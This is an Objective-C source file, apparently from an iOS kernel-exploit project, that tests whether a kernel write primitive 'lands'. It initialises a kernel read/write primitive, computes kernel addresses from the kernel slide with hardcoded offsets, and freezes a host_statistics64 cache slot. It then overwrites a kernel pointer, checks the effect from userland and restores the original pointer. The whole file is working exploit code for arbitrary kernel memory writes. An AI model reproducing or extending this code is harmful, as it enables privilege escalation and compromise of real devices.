// Store-landing test that observes ONLY through userland host_statistics64().
// No ANE read path is used to judge the result.
#import "store_probe.h"
#import "krw.h"
#import <mach/mach.h>
#import <mach/host_info.h>
#import <sys/sysctl.h>

static void SPLog(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[sp] %@", line);
}

static NSString *SPFlavor(int flavor, uint32_t count) {
    uint32_t w[64] = {0};
    mach_msg_type_number_t c = count < 64 ? count : 64;
    kern_return_t kr = host_statistics64(mach_host_self(), flavor,
                                         (host_info64_t)w, &c);
    NSMutableString *s = [NSMutableString stringWithFormat:@"kr=0x%x n=%u", kr, (unsigned)c];
    if (kr == KERN_SUCCESS) {
        for (unsigned i = 0; i < c && i < 8; i++) [s appendFormat:@" %08x", w[i]];
    }
    return s;
}

void StoreProbeStart(void (^finished)(BOOL ok, NSString *summary)) {
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *opt = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/enable_a15_krw_io"];
        [@"1" writeToFile:opt atomically:YES encoding:NSUTF8StringEncoding error:NULL];
        krw_probe_override_sink(0, 0);
        krw_probe_override_read_mode(0);
        krw_probe_override_carrier_route(0);
        krw_probe_override_ack_slot(0);
        krw_probe_override_ack_flavor(0);

        if (!krw_is_ready()) {
            SPLog(@"store probe: krw_init ...");
            int st = krw_init(^(NSString *l) { SPLog(@"%@", l); });
            if (st != KRWStatusOK) {
                NSString *m = [NSString stringWithFormat:@"init failed: %@", krw_last_error()];
                SPLog(@"%@", m);
                if (finished) finished(NO, m);
                return;
            }
        }
        KRWInfo info = krw_info();
        uint64_t slide = info.kernelSlide;
        uint64_t table = 0xfffffff00acec0c8ULL + slide;
        uint64_t slot7Ctl = table + 7 * 0x28;            // flavor 3 -> index 7
        uint64_t slot7PtrField = slot7Ctl + 0x18;
        uint64_t origPtr7 = 0xfffffff00ad7a8ecULL + slide;  // flavor 3 backing
        uint64_t backing1 = 0xfffffff00ad7a650ULL + slide;  // host_vm_info64 backing

        NSString *f3Base = SPFlavor(3, 4);
        SPLog(@"BASELINE F3 = %@", f3Base);
        SPLog(@"BASELINE F1 = %@", SPFlavor(1, 6));

        // Freeze slot 7 timestamp so host_statistics64 takes the cache-hit memcpy
        // path (requires [entry] > now-threshold AND [entry+8] >= [entry+0x10]).
        int f0 = krw_kmax64(slot7Ctl, UINT64_MAX);
        int f8 = krw_kmax64(slot7Ctl + 8, 0x100);
        SPLog(@"freeze slot7 ts=%d cnt=%d -> F3 = %@", f0, f8, SPFlavor(3, 4));

        // TEST 1: compose an exact pointer write to slot7+0x18 -> backing1.
        // Composed via kzero64 + kmax64 (krw_kwrite64_exact fails restore verify,
        // so use explicit kzero64/kmax64 and read back via flavor 3).
        int z = krw_kzero64(slot7PtrField);
        int m = krw_kmax64(slot7PtrField, backing1);
        NSString *after = SPFlavor(3, 4);
        SPLog(@"TEST1 kzero64=%d kmax64(%#llx)=%d -> F3 = %@ (landed=%d)",
              z, backing1, m, after, [after isEqualToString:SPFlavor(3, 4)] &&
              ![after isEqualToString:f3Base] && ![after containsString:@"00000000 00000000"] ? 1 : 0);

        // Cleanup: restore original pointer and unfreeze
        krw_kzero64(slot7PtrField);
        krw_kmax64(slot7PtrField, origPtr7);
        krw_kmax64(slot7Ctl, 1);
        SPLog(@"CLEANUP F3 = %@", SPFlavor(3, 4));

        NSString *summary = [NSString stringWithFormat:@"F3 base: %@ → after: %@", f3Base, after];
        if (finished) finished(YES, summary);
    });
}
